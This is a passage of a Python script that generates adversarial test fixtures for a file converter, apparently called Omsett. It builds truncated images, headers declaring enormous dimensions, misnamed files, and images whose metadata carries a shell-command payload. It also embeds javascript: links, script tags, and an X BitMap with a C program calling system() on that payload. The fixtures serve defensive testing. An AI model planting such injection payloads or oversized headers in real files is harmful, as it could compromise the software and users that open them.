    "vimwiki": ("code.vimwiki", "= %s =\n\n%s\n\n[[javascript:%s|a link]]\n\n{{javascript:%s}}\n\n%s" % (C, C, MARK, MARK, TABLE)),
    "pod": ("code.pod", "=head1 %s\n\n%s\n\nL<a link|javascript:%s>\n\n=begin html\n\n<script>%s</script>\n\n=end html\n\n=for html <script>%s</script>\n\n=cut\n" % (C, C, MARK, MARK, MARK)),
}
# What each reader does with the payload: most read it as the words it is; a few cannot read it
# as their format at all and say so, which is also an answer.
MARKS_REFUSED = {}
for fmt, (name, text) in MARKS_CODE.items():
    code(name, text.encode(), WHY % "as a heading, as text, as the address of a link, in a table, and as a piece of a web page or a command wherever the format has a way to carry one", fmt, node=MARKS_REFUSED.get(fmt, "succeeds"))


# --- the long tail of pictures: film, X Window, old Macs, research --------------------------------
PICS = {
    # id: (folder, file, name as people say it)
    "dpx": ("dpx", "sample.dpx", "DPX"), "cin": ("cin", "sample.cin", "Cineon"), "j2k": ("j2k", "sample.j2k", "JPEG 2000 codestream"),
    "farbfeld": ("farbfeld", "sample.ff", "Farbfeld"), "pfm": ("pfm", "sample.pfm", "Portable FloatMap"), "xpm": ("xpm", "sample.xpm", "X PixMap"),
    "xbm": ("xbm", "sample.xbm", "X BitMap"), "pict": ("pict", "sample.pict", "PICT"), "miff": ("miff", "sample.miff", "MIFF"),
    "jng": ("jng", "sample.jng", "JNG"), "dcx": ("dcx", "sample.dcx", "DCX"), "viff": ("viff", "sample.viff", "VIFF"),
    "vicar": ("vicar", "sample.vicar", "VICAR"), "pgx": ("pgx", "sample.pgx", "PGX"), "fl32": ("fl32", "sample.fl32", "FL32"),
}
G = "damage"
for fmt, (folder, name, label) in PICS.items():
    whole = read(folder, name)
    trap(f"truncated.{name.split('.')[1]}", whole[: len(whole) // 2], f"A sound {label} file cut off halfway through.", fmt, node="fails", group=G)

G = "size"
_big = bytearray(read("dpx", "sample.dpx")); _big[772:780] = struct.pack("<II", 60000, 60000)
trap("huge-declared.dpx", bytes(_big), "A small DPX frame whose header states 60,000 pixels a side.", "dpx", guard="refused", group=G)
_big = bytearray(read("cin", "sample.cin")); _big[200:208] = struct.pack(">II", 60000, 60000)
trap("huge-declared.cin", bytes(_big), "A small Cineon frame whose header states 60,000 pixels a side.", "cin", guard="refused", group=G)
trap("huge-declared.ff", b"farbfeld" + struct.pack(">II", 60000, 60000) + bytes(64), "Farbfeld's sixteen-byte header, stating 60,000 pixels a side, and sixty-four bytes of picture.", "farbfeld", guard="refused", group=G)
trap("huge-declared.pfm", b"PF\n60000 60000\n-1.0\n" + bytes(64), "A Portable FloatMap that states 60,000 pixels a side in its first line of text and holds sixty-four bytes.", "pfm", guard="refused", group=G)
trap("huge-declared.xbm", b"#define big_width 60000\n#define big_height 60000\nstatic unsigned char big_bits[] = {\n 0x00, 0x01 };\n", "An X BitMap, which is program text, defining a width and height of 60,000 and two bytes of picture.", "xbm", guard="refused", group=G)
trap("huge-declared.xpm", b'/* XPM */\nstatic char *big[] = {\n"60000 60000 1 1",\n"a c #000000",\n"a"\n};\n', "An X PixMap that states 60,000 pixels a side and holds one.", "xpm", guard="refused", group=G)
trap("huge-declared.fl32", b"FL32" + struct.pack("<III", 60000, 60000, 3) + bytes(64), "An FL32 header stating 60,000 pixels a side, and sixty-four bytes of picture.", "fl32", guard="refused", group=G)
trap("huge-declared.pgx", b"PG ML + 8 60000 60000\n" + bytes(64), "A PGX whose one line of text states 60,000 pixels a side.", "pgx", guard="refused", group=G)

G = "identity"
trap("notes-that-begin-like-a-floatmap.pfm", b"PF is the abbreviation we use for the pension fund.\nSee the minutes.\n", "Plain text that begins with the two letters a Portable FloatMap does. Those letters are followed by a size, or the file is not one.", "unknown", group=G)
trap("program-that-defines-a-width.xbm", b"#define MAX_width 80\n#include <stdio.h>\nint main(void) { return 0; }\n", "A C program whose first line defines a width. An X BitMap defines a width, a height and then its bits.", "unknown", group=G)
trap("png-named.dpx", read("png", "sample.png"), "A PNG, named as a frame of film.", "png", mismatch=True, node="succeeds", group=G)

G = "code"
PIC_WHY = "The adversarial payload %s. Nothing in it may run, and none of it is carried across."
_p = (CANARY + " " + SHELL).encode()

def planted(folder, name, at, room):
    data = bytearray(read(folder, name))
    data[at:at + room] = (_p + bytes(room))[:room]
    return bytes(data)

code("code.dpx", planted("dpx", "sample.dpx", 16, 644), PIC_WHY % "in the file name, the maker, the project and the copyright notice a DPX header carries", "dpx", node="succeeds", absent="omsett_canary")
code("code.cin", planted("cin", "sample.cin", 32, 100), PIC_WHY % "in the file name a Cineon header carries", "cin", node="succeeds", absent="omsett_canary")
code("code.viff", planted("viff", "sample.viff", 8, 512), PIC_WHY % "in the 512 bytes a VIFF header keeps for a comment", "viff", node="succeeds", absent="omsett_canary")
code("code.pict", planted("pict", "sample.pict", 0, 512), PIC_WHY % "in the 512 bytes at the start of a PICT file, which belong to whatever program wrote it", "pict", node="succeeds", absent="omsett_canary")
_dcx = read("dcx", "sample.dcx")
_page = struct.unpack("<I", _dcx[4:8])[0]
code("code.dcx", planted("dcx", "sample.dcx", _page + 74, 54), PIC_WHY % "in the fifty-four spare bytes of the header of a DCX file's first page", "dcx", node="succeeds", absent="omsett_canary")
for fmt in ("farbfeld", "pfm", "pgx", "fl32"):
    folder, name, label = PICS[fmt]
    code(f"code.{name.split('.')[1]}", read(folder, name) + b"\n" + _p + b"\n", PIC_WHY % f"after the picture: {label} has no place for words, so it is written past the last pixel", fmt, node="succeeds", absent="omsett_canary")
_j2k = read("j2k", "sample.j2k")
_siz = 4 + struct.unpack(">H", _j2k[4:6])[0]
code("code.j2k", _j2k[:_siz] + b"\xff\x64" + struct.pack(">HH", len(_p) + 4, 1) + _p + _j2k[_siz:], PIC_WHY % "in a comment, which a JPEG 2000 codestream may carry anywhere among its marks", "j2k", node="succeeds", absent="omsett_canary")
_jng = read("jng", "sample.jng")
_text = b"tEXt" + b"Comment\x00" + _p
_after = 8 + 12 + struct.unpack(">I", _jng[8:12])[0]
code("code.jng", _jng[:_after] + struct.pack(">I", len(_text) - 4) + _text + struct.pack(">I", zlib.crc32(_text)) + _jng[_after:], PIC_WHY % "in a note of text, which a JNG carries as a PNG does", "jng", node="succeeds", absent="omsett_canary")
_xpm = read("xpm", "sample.xpm").decode()
code("code.xpm", _xpm.replace("/* columns rows colors chars-per-pixel */", "/* %s */" % CANARY.replace("*/", "* /"), 1).replace("static char *_[]", "static char *%s[]" % "omsett_canary_x", 1).encode() + ("/* %s */\n" % SHELL).encode(),
     PIC_WHY % "in the comments of an X PixMap, which is program text, and in the name it gives its picture", "xpm", node="succeeds", absent="omsett_canary")
_xbm = read("xbm", "sample.xbm").decode()
code("code.xbm", (_xbm.replace("image_", "omsett_canary_") + "/* %s */\nint main(void) { return system(\"%s\"); }\n" % (CANARY.replace("*/", "* /"), SHELL)).encode(),
     PIC_WHY % "in the names an X BitMap gives its width, height and bits, and as a program after them: the file is C, and is read as a picture and never compiled", "xbm", node="succeeds", absent="omsett_canary")
_miff = read("miff", "sample.miff")
_at = _miff.index(b"\n", _miff.index(b"id=ImageMagick")) + 1
code("code.miff", _miff[:_at] + b"comment={" + _p.replace(b"}", b")").replace(b"{", b"(") + b"}\nlabel={" + SHELL.encode() + b"}\n" + _miff[_at:], PIC_WHY % "in the comment and the label a MIFF header carries", "miff", node="succeeds", absent="omsett_canary")
_vicar = read("vicar", "sample.vicar")
_label = _vicar[:4096].rstrip(b" \x00")
_note = b" NOTE='" + _p.replace(b"'", b'"') + b"'"
code("code.vicar", (_label + _note + b" " * 4096)[:4096] + _vicar[4096:], PIC_WHY % "in a note in the label of text a VICAR picture opens with", "vicar", node="succeeds", absent="omsett_canary")

# --- camera raw: cut from samples that are fetched, not kept ----------------------------------------
# The samples are several megabytes each and are not in the repository (fixtures/_fetched). The
# files below are made from them by fetch-samples.mjs; here is only what must happen to each.
def fetched_trap(name, why, detect, node, group, **more):
    manifest.append({"file": name, "group": group, "why": why, "detect": detect, "mismatch": False, "guard": "ok", "node": node,
                     "browser": node, "note": more.get("note"), "absent": more.get("absent"), "to": None, "fetched": True})

with open(os.path.join(FIXTURES, "_fetched", "payload.txt"), "w") as out:
    out.write(CANARY + " " + SHELL)
with open(os.path.join(FIXTURES, "_fetched", "samples.json")) as source:
    RAWS = json.load(source)
RAW_NAMES = {"cr2": "Canon CR2", "cr3": "Canon CR3", "crw": "Canon CRW", "nef": "Nikon NEF", "arw": "Sony ARW", "raf": "Fujifilm RAF", "orf": "Olympus ORF", "rw2": "Panasonic RW2"}
for raw in RAWS:
    fmt, ending = raw["format"], raw["file"].split(".")[-1]
    # Those built as a TIFF are refused by Omsett's own arithmetic, in its words; the rest by the decoder.
    fetched_trap(f"truncated.{ending}", f"A sound {RAW_NAMES[fmt]} raw file ({raw['camera']}) cut off halfway through.", fmt, "fails", "damage",
                 note="This file is damaged: the file stops before the end of a picture it says it holds" if fmt in ("cr2", "nef", "arw", "orf", "rw2") else None)
    fetched_trap(f"code.{ending}", PIC_WHY % f"wherever a {RAW_NAMES[fmt]} raw file keeps words other than the camera's name (the program, the date, the photographer, a description, the copyright), and whole after its last byte",
                 fmt, "succeeds", "code", absent="omsett_canary")
fetched_trap("cut-near-the-end.arw", "A Sony raw file with its last tenth missing. The decoder fills what is missing with nothing and reports a whole picture; Omsett adds up where the file says its pictures are, and refuses one that does not hold them.",
             "arw", "fails", "damage", note="This file is damaged: the file stops before the end of a picture it says it holds")
fetched_trap("packing-omsett-cannot-check.rw2", "A Panasonic raw file that says its picture is packed in a way Omsett has no length worked out for. A Panasonic file never says how long its picture is, so one whose length cannot be worked out cannot be checked for being whole, and is refused in those words.",
             "rw2", "fails", "damage", note="This file is damaged: This Panasonic raw file packs its picture in a way Omsett cannot check is all there, so it is not converted.")

def tiff_by(maker):
    """A TIFF of 8 by 8 grey pixels, with its camera's maker named and nothing a raw file has."""
    name = maker.encode() + b"\x00"
    entries = [(256, 3, 1, 8), (257, 3, 1, 8), (258, 3, 1, 8), (259, 3, 1, 1), (262, 3, 1, 1), (271, 2, len(name), 0), (273, 4, 1, 0), (277, 3, 1, 1), (278, 3, 1, 8), (279, 4, 1, 64)]
    after = 8 + 2 + len(entries) * 12 + 4
    out = b"II*\x00" + struct.pack("<I", 8) + struct.pack("<H", len(entries))
    for tag, kind, count, value in entries:
        value = after if tag == 271 else after + len(name) if tag == 273 else value
        out += struct.pack("<HHI", tag, kind, count) + (struct.pack("<H", value) + b"\x00\x00" if kind == 3 else struct.pack("<I", value))
    return out + struct.pack("<I", 0) + name + bytes(range(0, 256, 4))

def tiff_lists_last(width, height):
    """A TIFF in colour, unpacked, with its list of entries after the picture, as libvips and many others write one."""
    pixels = bytes((x * 255 // width, y * 255 // height, (x ^ y) & 255)[c] for y in range(height) for x in range(width) for c in range(3))
    at = 8 + len(pixels)
    entries = [(256, 4, 1, width), (257, 4, 1, height), (258, 3, 3, at + 2 + 10 * 12 + 4), (259, 3, 1, 1), (262, 3, 1, 2), (273, 4, 1, 8), (277, 3, 1, 3), (278, 4, 1, height), (279, 4, 1, len(pixels)), (284, 3, 1, 1)]
    out = b"II*\x00" + struct.pack("<I", at) + pixels + struct.pack("<H", len(entries))
    for tag, kind, count, value in entries:
        out += struct.pack("<HHI", tag, kind, count) + (struct.pack("<H", value) + b"\x00\x00" if kind == 3 and count == 1 else struct.pack("<I", value))
    return out + struct.pack("<I", 0) + struct.pack("<HHH", 8, 8, 8)

trap("lists-after-the-picture.tif", tiff_lists_last(600, 300), "A TIFF of 600 by 300 pixels, unpacked, whose list of entries comes after the picture, as many programs write it: more than half a megabyte into the file, past the part read to say what a file is. It is a TIFF, and its size is read from where the file says the list is.",
     "tiff", node="succeeds", group="unusual")
trap("picture-from-a-nikon.tif", tiff_by("NIKON CORPORATION"), "An ordinary TIFF that names Nikon as its camera's maker. A Nikon raw file is a TIFF too, and is known by a picture stored as the sensor recorded it; this has none, and is a TIFF.",
     "tiff", node="succeeds", group="identity")

with open(os.path.join(OUT, "manifest.json"), "w") as out:
    json.dump(manifest, out, indent=2)
    out.write("\n")
print(f"{len(manifest)} traps written to {OUT}")
